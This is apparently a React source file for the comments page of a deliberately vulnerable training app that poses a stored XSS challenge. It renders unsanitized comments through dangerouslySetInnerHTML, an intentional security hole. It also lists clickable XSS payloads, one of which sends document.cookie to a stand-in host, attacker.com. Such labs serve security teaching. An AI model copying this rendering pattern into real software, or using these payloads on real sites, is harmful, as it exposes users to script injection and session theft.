import { useState } from 'react';
import { AuthGuard } from '@/components/AuthGuard';
import { AppShell } from '@/components/layout/AppShell';
import { useListComments, usePostComment, getListCommentsQueryKey } from '@workspace/api-client-react';
import { useQueryClient } from '@tanstack/react-query';
import { MessageSquare, AlertTriangle, Send, Clock } from 'lucide-react';
import { ChallengeLabel } from '@/components/ChallengeLabel';
import { Button } from '@/components/ui/button';
import { Input } from '@/components/ui/input';
import { Textarea } from '@/components/ui/textarea';
import { FlagCapture } from '@/components/FlagCapture';

export default function Comments() {
  return (
    <AuthGuard>
      <AppShell>
        <CommentsContent />
      </AppShell>
    </AuthGuard>
  );
}

function CommentsContent() {
  const [author, setAuthor] = useState('');
  const [content, setContent] = useState('');
  const [error, setError] = useState<string | null>(null);
  const [flag, setFlag] = useState<string | null>(null);
  const queryClient = useQueryClient();

  const { data: comments, isLoading } = useListComments();
  const postComment = usePostComment();

  const handleSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    if (!author.trim() || !content.trim()) return;
    setError(null);

    postComment.mutate(
      { data: { author: author.trim(), content } },
      {
        onSuccess: (result) => {
          setAuthor('');
          setContent('');
          queryClient.invalidateQueries({ queryKey: getListCommentsQueryKey() });
          // Check if the comment response has a flag (for challenge tracking)
          const r = result as typeof result & { flag?: string | null };
          if (r.flag) {
            setFlag(r.flag);
          }
        },
        onError: () => {
          setError('Failed to post comment.');
        },
      }
    );
  };

  return (
    <div className="p-6 max-w-3xl mx-auto space-y-6">
      <div>
        <div className="flex items-center gap-2 mb-1">
          <MessageSquare className="w-4 h-4 text-primary" />
          <span className="text-xs text-muted-foreground tracking-widest uppercase" style={{ fontFamily: 'Space Mono, monospace' }}>
            Guestbook
          </span>
        </div>
        <h1 className="text-xl font-bold text-foreground">Comments Board</h1>
        <p className="text-xs text-muted-foreground mt-1">
          Post and view comments — content is rendered without sanitization
        </p>
      </div>

      <ChallengeLabel
        number={4}
        title="Stored XSS — Persistent Cross-Site Scripting"
        type="STORED XSS"
        hint='Comment content is stored as-is and rendered with dangerouslySetInnerHTML. Inject a <script> tag or event handler — it will execute for every user who loads this page.'
      />

      {/* XSS warning */}
      <div className="border border-red-500/30 rounded bg-red-950/20 p-3 flex items-start gap-2">
        <AlertTriangle className="w-3.5 h-3.5 text-red-400 flex-shrink-0 mt-0.5" />
        <p className="text-xs text-red-300/80">
          <span className="text-red-400 font-medium">XSS Sink Active:</span>{' '}
          Comment content is rendered with{' '}
          <code className="bg-red-900/40 px-1 rounded text-red-300" style={{ fontFamily: 'Space Mono, monospace' }}>
            dangerouslySetInnerHTML
          </code>
          . No sanitization applied.
        </p>
      </div>

      {/* Post form */}
      <div className="border border-border rounded bg-card overflow-hidden">
        <div className="px-4 py-3 bg-muted border-b border-border">
          <span className="text-xs text-muted-foreground tracking-widest uppercase" style={{ fontFamily: 'Space Mono, monospace' }}>
            Post a Comment
          </span>
        </div>
        <form onSubmit={handleSubmit} className="p-4 space-y-3">
          <div>
            <label className="block text-xs text-muted-foreground tracking-wider uppercase mb-1" style={{ fontFamily: 'Space Mono, monospace' }}>
              Author
            </label>
            <Input
              value={author}
              onChange={e => setAuthor(e.target.value)}
              placeholder="your name"
              className="bg-background border-input text-sm"
              style={{ fontFamily: 'Space Mono, monospace' }}
              data-testid="input-comment-author"
            />
          </div>
          <div>
            <label className="block text-xs text-muted-foreground tracking-wider uppercase mb-1" style={{ fontFamily: 'Space Mono, monospace' }}>
              Content <span className="text-red-400 normal-case tracking-normal font-normal">(unsanitized — XSS possible)</span>
            </label>
            <Textarea
              value={content}
              onChange={e => setContent(e.target.value)}
              placeholder="Enter your message... or a script tag"
              className="bg-background border-input text-sm resize-none"
              rows={3}
              data-testid="input-comment-content"
            />
          </div>

          {error && (
            <div className="text-xs text-destructive" style={{ fontFamily: 'Space Mono, monospace' }} data-testid="text-comment-error">
              {error}
            </div>
          )}

          <Button
            type="submit"
            disabled={postComment.isPending || !author.trim() || !content.trim()}
            className="bg-primary text-primary-foreground hover:bg-primary/90 gap-2"
            data-testid="button-post-comment"
          >
            <Send className="w-3.5 h-3.5" />
            {postComment.isPending ? 'Posting...' : 'Post Comment'}
          </Button>
        </form>
      </div>

      {/* XSS payload hints */}
      <div className="border border-border rounded bg-card p-4">
        <div className="text-xs text-muted-foreground tracking-widest uppercase mb-3" style={{ fontFamily: 'Space Mono, monospace' }}>
          XSS Payload Examples
        </div>
        <div className="space-y-1.5">
          {[
            '<script>alert(document.cookie)</script>',
            '<img src=x onerror="alert(1)">',
            '<svg onload=alert(document.domain)>',
            '<script>fetch("https://attacker.com?c="+document.cookie)</script>',
          ].map(p => (
            <div
              key={p}
              className="text-xs text-primary/80 bg-background/50 rounded px-2 py-1.5 border border-border/50 break-all cursor-pointer hover:bg-primary/5 transition-colors"
              style={{ fontFamily: 'Space Mono, monospace' }}
              onClick={() => setContent(p)}
              data-testid={`payload-xss-${p.slice(0, 20)}`}
            >
              {p}
            </div>
          ))}
        </div>
        <p className="text-[10px] text-muted-foreground mt-2">Click a payload to paste it into the form</p>
      </div>

      {/* Comments list */}
      <div>
        <div className="flex items-center justify-between mb-3">
          <span className="text-xs font-semibold text-muted-foreground tracking-widest uppercase" style={{ fontFamily: 'Space Mono, monospace' }}>
            Posted Comments
          </span>
          {comments && (
            <span className="text-xs text-muted-foreground" style={{ fontFamily: 'Space Mono, monospace' }}>
              {comments.length} entries
            </span>
          )}
        </div>

        {isLoading ? (
          <div className="space-y-3">
            {[...Array(3)].map((_, i) => (
              <div key={i} className="border border-border rounded bg-card p-4 animate-pulse">
                <div className="flex items-center gap-2 mb-2">
                  <div className="w-6 h-6 rounded bg-muted" />
                  <div className="h-3 bg-muted rounded w-24" />
                </div>
                <div className="space-y-1">
                  <div className="h-3 bg-muted rounded w-full" />
                  <div className="h-3 bg-muted rounded w-3/4" />
                </div>
              </div>
            ))}
          </div>
        ) : !comments?.length ? (
          <div className="border border-border rounded bg-card p-8 text-center">
            <MessageSquare className="w-8 h-8 text-muted-foreground mx-auto mb-2" />
            <p className="text-sm text-muted-foreground">No comments yet. Be the first to post.</p>
          </div>
        ) : (
          <div className="space-y-3">
            {comments.map(comment => (
              <div
                key={comment.id}
                className="border border-border rounded bg-card overflow-hidden"
                data-testid={`comment-${comment.id}`}
              >
                <div className="flex items-center gap-2 px-4 py-2 bg-muted/50 border-b border-border">
                  <div className="w-5 h-5 rounded bg-primary/10 border border-primary/20 flex items-center justify-center text-[10px] text-primary font-bold">
                    {comment.author.charAt(0).toUpperCase()}
                  </div>
                  <span className="text-xs font-medium text-foreground">{comment.author}</span>
                  <div className="flex items-center gap-1 ml-auto text-muted-foreground">
                    <Clock className="w-3 h-3" />
                    <span className="text-[10px]" style={{ fontFamily: 'Space Mono, monospace' }}>
                      {new Date(comment.createdAt).toLocaleString()}
                    </span>
                  </div>
                  <span className="text-[9px] text-muted-foreground/40" style={{ fontFamily: 'Space Mono, monospace' }}>
                    id:{comment.id}
                  </span>
                </div>
                {/* XSS SINK — dangerouslySetInnerHTML REQUIRED */}
                <div
                  className="px-4 py-3 text-sm text-foreground prose prose-invert max-w-none"
                  // eslint-disable-next-line react/no-danger
                  dangerouslySetInnerHTML={{ __html: comment.content }}
                  data-testid={`comment-content-${comment.id}`}
                />
              </div>
            ))}
          </div>
        )}
      </div>

      {flag && (
        <FlagCapture flag={flag} onDismiss={() => setFlag(null)} />
      )}
    </div>
  );
}
